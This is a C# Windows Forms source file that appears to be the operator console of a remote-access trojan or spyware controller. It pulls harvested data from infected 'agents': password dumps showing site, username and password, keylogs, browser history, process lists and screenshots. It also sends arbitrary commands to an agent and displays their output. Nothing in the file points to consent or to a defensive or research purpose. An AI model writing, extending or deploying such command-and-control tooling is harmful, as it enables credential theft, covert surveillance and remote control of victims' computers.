        private void DisplayMessageOnMessageSpliterPanel(AgentSinglePasswordDumpo messagee)
        {
            DisplayMessageOnMessageSpliterPanel(messagee.GetID(), "", "", "Site: " + messagee.GetSite() + "\n" + "Username: " + messagee.GetUsername() + "\n" + "Password: " + messagee.GetPassword());
        }
        private void DisplayMessageOnMessageSpliterPanel(AgentSingleHistoryDumpo messagee)
        {
            DisplayMessageOnMessageSpliterPanel(messagee.GetID(), messagee.GetCondition(), messagee.GetTimestamp().ToDateTime(), "Profile : " + messagee.GetProfile() + "\n" + "Browser : " + messagee.GetBrowser() + "\n" + "Site : " + messagee.GetSite());
        }
        private void DisplayMessageOnMessageSpliterPanel(AgentSingleProcessInfoo messagee)
        {
            DisplayMessageOnMessageSpliterPanel(messagee.GetID(), messagee.GetProcessName(), $"{messagee.GetWorkingTime()}", "");
        }
        private void DisplayMessageOnMessageSpliterPanel(string ID, string condition, DateTime time, string message)
        {
            AgentMessageSpliter_Label_ID.Text = ID;
            AgentMessageSpliter_Label_Condition.Text = condition;
            AgentMessageSpliter_Label_ReceivedTime.Text = time.ToLocalTime().ToString();
            AgentMessageSpliter_RichTextBox_Message.Text = message;
        }
        private void DisplayMessageOnMessageSpliterPanel(string ID, string condition, string time, string message)
        {
            AgentMessageSpliter_Label_ID.Text = ID;
            AgentMessageSpliter_Label_Condition.Text = condition;
            AgentMessageSpliter_Label_ReceivedTime.Text = time;
            AgentMessageSpliter_RichTextBox_Message.Text = message;
        }
        private void FindAndDeleteMessageFromList(ListBox.ObjectCollection list, string ID)
        {
            foreach (string item in list)
            {
                if (betweenStrings(item, "ID: ", " ") == ID)
                {
                    list.Remove(item);
                }
                return;
            }
        }
        private void ClearMessageOnMessageSpliterPanel(string ID = null)
        {
            if (ID != null)
                FindAndDeleteMessageFromList(AgentMessageSpliter_ListBox.Items, ID);
            AgentMessageSpliter_Label_ID.Text = "";
            AgentMessageSpliter_Label_Condition.Text = "";
            AgentMessageSpliter_Label_ReceivedTime.Text = "";
            AgentMessageSpliter_RichTextBox_Message.Text = "";
            AgentMessageSpliter_ListBox.Items.Clear();
        }
        private void AgentMessageSpliter_Button_Delete_Click(object sender, EventArgs e)
        {
            if (AgentMessageSpliter_Label_ID.Text != "")
            {

                switch (LastMessageSpliterType)
                {
                    case "Messages":
                        net.SendEncryptedStringToServer("DELETE_MESSAGE" + Protocol.Delimiters.Program + CurrentAgentID + Protocol.Delimiters.Program + LastMessageSpliterType.ToUpper() + Protocol.Delimiters.Program + AgentMessageSpliter_Label_ID.Text);
                        ClearMessageOnMessageSpliterPanel(AgentMessageSpliter_Label_ID.Text);
                        net.SendEncryptedStringToServer("GIVE_ALL" + Protocol.Delimiters.Program + CurrentAgentID + Protocol.Delimiters.Program + LastMessageSpliterType.ToUpper());
                        int size = int.Parse(net.ReceiveDecryptedMessageToString());
                        byte[] received = net.ReceiveDecryptedMessageToBytes(size);
                        AgentMultipleMessagess info = new AgentMultipleMessagess(received);
                        DisplayMessagesListOnMessageSpliterPanel(info);
                        break;
                    case "KeyLog":
                        net.SendEncryptedStringToServer("DELETE_MESSAGE" + Protocol.Delimiters.Program + CurrentAgentID + Protocol.Delimiters.Program + LastMessageSpliterType.ToUpper() + Protocol.Delimiters.Program + AgentMessageSpliter_Label_ID.Text);
                        ClearMessageOnMessageSpliterPanel(AgentMessageSpliter_Label_ID.Text);
                        net.SendEncryptedStringToServer("GIVE_ALL" + Protocol.Delimiters.Program + CurrentAgentID + Protocol.Delimiters.Program + LastMessageSpliterType.ToUpper());
                        size = int.Parse(net.ReceiveDecryptedMessageToString());
                        received = net.ReceiveDecryptedMessageToBytes(size);
                        AgentMultipleKeylogIntervalo infoo = new AgentMultipleKeylogIntervalo(received);
                        DisplayMessagesListOnMessageSpliterPanel(infoo);
                        break;
                    case "Process":
                        net.SendEncryptedStringToServer("DELETE_MESSAGE" + Protocol.Delimiters.Program + CurrentAgentID + Protocol.Delimiters.Program + LastMessageSpliterType.ToUpper() + Protocol.Delimiters.Program + AgentMessageSpliter_Label_ID.Text);
                        ClearMessageOnMessageSpliterPanel(AgentMessageSpliter_Label_ID.Text);
                        net.SendEncryptedStringToServer("GIVE_ALL" + Protocol.Delimiters.Program + CurrentAgentID + Protocol.Delimiters.Program + LastMessageSpliterType.ToUpper());
                        size = int.Parse(net.ReceiveDecryptedMessageToString());
                        received = net.ReceiveDecryptedMessageToBytes(size);
                        AgentMultipleProcessInfoo infooo = new AgentMultipleProcessInfoo(received);
                        DisplayMessagesListOnMessageSpliterPanel(infooo);
                        break;
                    case "HistoryDump":
                        net.SendEncryptedStringToServer("DELETE_MESSAGE" + Protocol.Delimiters.Program + CurrentAgentID + Protocol.Delimiters.Program + LastMessageSpliterType.ToUpper() + Protocol.Delimiters.Program + AgentMessageSpliter_Label_ID.Text);
                        ClearMessageOnMessageSpliterPanel(AgentMessageSpliter_Label_ID.Text);
                        net.SendEncryptedStringToServer("GIVE_ALL" + Protocol.Delimiters.Program + CurrentAgentID + Protocol.Delimiters.Program + LastMessageSpliterType.ToUpper());
                        size = int.Parse(net.ReceiveDecryptedMessageToString());
                        received = net.ReceiveDecryptedMessageToBytes(size);
                        AgentMultipleHistoryDumpo infoooo = new AgentMultipleHistoryDumpo(received);
                        DisplayMessagesListOnMessageSpliterPanel(infoooo);
                        break;
                    case "PasswordDump":
                        net.SendEncryptedStringToServer("DELETE_MESSAGE" + Protocol.Delimiters.Program + CurrentAgentID + Protocol.Delimiters.Program + LastMessageSpliterType.ToUpper() + Protocol.Delimiters.Program + AgentMessageSpliter_Label_ID.Text);
                        ClearMessageOnMessageSpliterPanel(AgentMessageSpliter_Label_ID.Text);
                        net.SendEncryptedStringToServer("GIVE_ALL" + Protocol.Delimiters.Program + CurrentAgentID + Protocol.Delimiters.Program + LastMessageSpliterType.ToUpper());
                        size = int.Parse(net.ReceiveDecryptedMessageToString());
                        received = net.ReceiveDecryptedMessageToBytes(size);
                        AgentMultiplePasswordDumpo infooooo = new AgentMultiplePasswordDumpo(received);
                        DisplayMessagesListOnMessageSpliterPanel(infooooo);
                        break;
                }
            }
        }
        private string LastMessageSpliterType = "";

        private void AgentMessageSpliter_Button_Back_Click(object sender, EventArgs e)
        {
            ClearMessageOnMessageSpliterPanel();
            AgentMessageSpliter_GroupBox.Visible = false;
        }

        private void AgentMessageSpliter_Button_Refresh_Click(object sender, EventArgs e)
        {
            SetUpMessageSpliterPanel(LastMessageSpliterType);
        }

        private void AgentInfo_Button_Messages_Click(object sender, EventArgs e)
        {
            AgentMessageSpliter_GroupBox.Visible = true;
            LastMessageSpliterType = "Messages";
            SetUpMessageSpliterPanel(LastMessageSpliterType);
        }

        //private void AgentInfo_Button_Rules_Click(object sender, EventArgs e)
        //{

        //}

        //private void AgentInfo_Button_BrowserHistory_Click(object sender, EventArgs e)
        //{

        //}

        private void AgentInfo_Button_Keylogs_Click(object sender, EventArgs e)
        {
            AgentMessageSpliter_GroupBox.Visible = true;
            LastMessageSpliterType = "KeyLog";
            SetUpMessageSpliterPanel(LastMessageSpliterType);
        }

        //private void AgentInfo_Button_Screenshots_Click(object sender, EventArgs e)
        //{

        //}

        //private void AgentInfo_Button_Passwords_Click(object sender, EventArgs e)
        //{

        //}

        private void AgentInfo_Button_Processes_Click(object sender, EventArgs e)
        {
            AgentMessageSpliter_GroupBox.Visible = true;
            LastMessageSpliterType = "Process";
            SetUpMessageSpliterPanel(LastMessageSpliterType);
        }

        private void AgentInfo_Button_BrowserHistory_Click(object sender, EventArgs e)
        {
            AgentMessageSpliter_GroupBox.Visible = true;
            LastMessageSpliterType = "HistoryDump";
            SetUpMessageSpliterPanel(LastMessageSpliterType);
        }

        private void AgentInfo_Button_Passwords_Click(object sender, EventArgs e)
        {
            AgentMessageSpliter_GroupBox.Visible = true;
            LastMessageSpliterType = "PasswordDump";
            SetUpMessageSpliterPanel(LastMessageSpliterType);
        }

        private void AgentInfo_Button_Screenshots_Click(object sender, EventArgs e)
        {
            AgentInfo_Button_Screenshots.Enabled = false;
            net.SendEncryptedStringToServer("GIVE_ALL" + Protocol.Delimiters.Program + CurrentAgentID + Protocol.Delimiters.Program + "SCREENSHOTS");
            int size = int.Parse(net.ReceiveDecryptedMessageToString());
            byte[] received = net.ReceiveDecryptedMessageToBytes(size);
            AgentMultipleScreenShoto lastrule = new AgentMultipleScreenShoto(received);
            CreateAndSortAgentScreenshotsFile(lastrule.GetList());
            AgentInfo_Button_Screenshots.Enabled = true;

        }
        private void CreateAndSortAgentScreenshotsFile(List<AgentSingleScreenShoto> screenshots)
        {
            List<AgentSingleScreenShoto> sorted = screenshots.OrderByDescending(x => x.GetTimestamp()).ToList();
            if (!Directory.Exists("ScreenShots"))
            {
                Directory.CreateDirectory("ScreenShots");
            }
            foreach (var screenshot in sorted)
            {
                if (!Directory.Exists(screenshot.GetCondition()))
                {
                    Directory.CreateDirectory("ScreenShots\\" + screenshot.GetCondition());
                }
                var fs = File.Create("ScreenShots\\" + screenshot.GetCondition() + "\\" + screenshot.GetTimestamp().ToString().Replace("/", "-").Replace(":", "_") + ".png");
                fs.Write(screenshot.GetScreenshot(), 0, screenshot.GetScreenshot().Length);
                fs.Close();
            }
        }
        private void ClearAgentRulePanel()
        {
            AgentRule_RichText_CurrentRule.Text = "";
            AgentRule_Label_ID.Text = "";
            AgentRule_Label_CreatedTime.Text = "";
        }
        private void SetupAgentRulePanel(string AgentID)
        {
            net.SendEncryptedStringToServer("GIVE_AGENT_CURRENT_RULE" + Protocol.Delimiters.Program + AgentID);
            int size = int.Parse(net.ReceiveDecryptedMessageToString());
            byte[] received = net.ReceiveDecryptedMessageToBytes(size);
            AgentSingleRuleo lastrule = new AgentSingleRuleo(received);
            AgentRule_RichText_CurrentRule.Text = lastrule.GetRule();
            AgentRule_Label_ID.Text = lastrule.GetID();
            AgentRule_Label_CreatedTime.Text = lastrule.GetTimestamp().ToString();
        }
        private void AgentInfo_Button_Rules_Click(object sender, EventArgs e)
        {
            SetupAgentRulePanel(CurrentAgentID);
            AgentRule_GroupBox.Visible = true;
            AgentMessageSpliter_GroupBox.Visible = true;
        }
        private bool IsInEditRuleState = false;
        private void AgentRule_Button_Edit_Click(object sender, EventArgs e)
        {
            if (IsInEditRuleState)
            {
                net.SendEncryptedStringToServer("INCOMING_MESSAGE" + Protocol.Delimiters.Program + "ADD_LAST_RULE" + Protocol.Delimiters.Program + CurrentAgentID);
                net.SendEncryptedLenAndBytesToServer(new AgentSingleRuleo("dddd", AgentRule_RichText_CurrentRule.Text, DateTime.Now).ToByteArray());
                SetupAgentRulePanel(CurrentAgentID);
                AgentRule_RichText_CurrentRule.ReadOnly = true;
                IsInEditRuleState = false;

            }
            else
            {
                IsInEditRuleState = true;
                AgentRule_RichText_CurrentRule.ReadOnly = false;
            }
        }
        private void AgentRule_Button_Back_Click(object sender, EventArgs e)
        {
            AgentMessageSpliter_GroupBox.Visible = false;
            AgentRule_GroupBox.Visible = false;
            ClearAgentRulePanel();
        }
        private void InsertAgentCommandFromListToPanel(AgentSingleCommandOutputo command)
        {
            AgentCommand_RichText_LastCommand.Text = command.GetCommand();
            AgentCommand_RichBox_LastOutput.Text = command.GetCommandOutput();
            AgentCommand_Label_ID.Text = $"{command.GetCommandID()}";
        }
        private void FindCommandInListByID(List<AgentSingleCommandOutputo> outputos, string ID) { 
            foreach (var command in outputos)
            {
                if (command.GetCommandID() == ID)
                {
                    InsertAgentCommandFromListToPanel(command);
                    return;
                }
            }
        }
        private void SetUpAgentCommandPanel(string AgentID)
        {
            AgentCommand_RichText_Command.Text = "";
            AgentCommand_ListBox_CommandList.Items.Clear();
            net.SendEncryptedStringToServer("GIVE_ALL" + Protocol.Delimiters.Program + AgentID + Protocol.Delimiters.Program + "COMMANDS");
            int size = int.Parse(net.ReceiveDecryptedMessageToString());
            byte[] received = net.ReceiveDecryptedMessageToBytes(size);
            AgentMultipleCommandOutputso commands = new AgentMultipleCommandOutputso(received);
            var commandsList = commands.GetList();
            foreach (var command in commandsList)
            {
                AgentCommand_ListBox_CommandList.Items.Add(command.ToString());
            }
            AgentCommand_ListBox_CommandList.DoubleClick += (sender, e) =>
           {
               ListBox list = (ListBox)sender;
               if (list.SelectedItem != null)
               {
                   string ID = betweenStrings(list.SelectedItem.ToString(), "ID: ", " ");
                   FindCommandInListByID(commandsList, ID);
                   //InsertAgentCommandFromListToPanel(command);
               }
           };
            AgentCommand_ListBox_CommandList.KeyUp += (sender, e) =>
           {
               ListBox list = (ListBox)sender;
               if (list.SelectedItem != null)
               {
                   string ID = betweenStrings(list.SelectedItem.ToString(), "ID: ", " ");
                   var command = commandsList.Find(x => $"{x.GetCommandID()}" == ID);
                   InsertAgentCommandFromListToPanel(command);
               }
           };
            AgentCommand_ListBox_CommandList.KeyDown += (sender, e) =>
           {
               ListBox list = (ListBox)sender;
               if (list.SelectedItem != null)
               {
                   string ID = betweenStrings(list.SelectedItem.ToString(), "ID: ", " ");
                   var command = commandsList.Find(x => $"{x.GetCommandID()}" == ID);
                   InsertAgentCommandFromListToPanel(command);
               }
           };
        }

        private void AgentCommand_Button_Send_Click(object sender, EventArgs e)
        {
            if (!string.IsNullOrEmpty(AgentCommand_RichText_Command.Text))
            {
                AgentCommand_Button_Send.Enabled = false;
                net.SendEncryptedStringToServer("INCOMING_MESSAGE" + Protocol.Delimiters.Program + "SEND_COMMAND_TO_AGENT" + Protocol.Delimiters.Program + CurrentAgentID);
                net.SendEncryptedLenAndBytesToServer(Encoding.UTF8.GetBytes(AgentCommand_RichText_Command.Text));
                Thread.Sleep(2000);
                SetUpAgentCommandPanel(CurrentAgentID);
                AgentCommand_Button_Send.Enabled = true;
            }
        }

        private void AgentInfo_Button_Commands_Click(object sender, EventArgs e)
        {
            SetUpAgentCommandPanel(CurrentAgentID);
            AgentMessageSpliter_GroupBox.Visible = true;
            AgentRule_GroupBox.Visible = true;
            AgentCommand_GroupBox.Visible = true;
        }
        private void ClearAgentCommandPanel()
        {
            AgentCommand_RichText_Command.Text = "";
            AgentCommand_RichText_LastCommand.Text = "";
            AgentCommand_RichBox_LastOutput.Text = "";
            AgentCommand_Label_ID.Text = "";
            AgentCommand_ListBox_CommandList.Items.Clear();
        }
        private void AgentCommand_Button_Back_Click(object sender, EventArgs e)
        {
            AgentMessageSpliter_GroupBox.Visible = false;
            AgentCommand_GroupBox.Visible = false;
            AgentRule_GroupBox.Visible = false;
            ClearAgentCommandPanel();
        }
    }
}
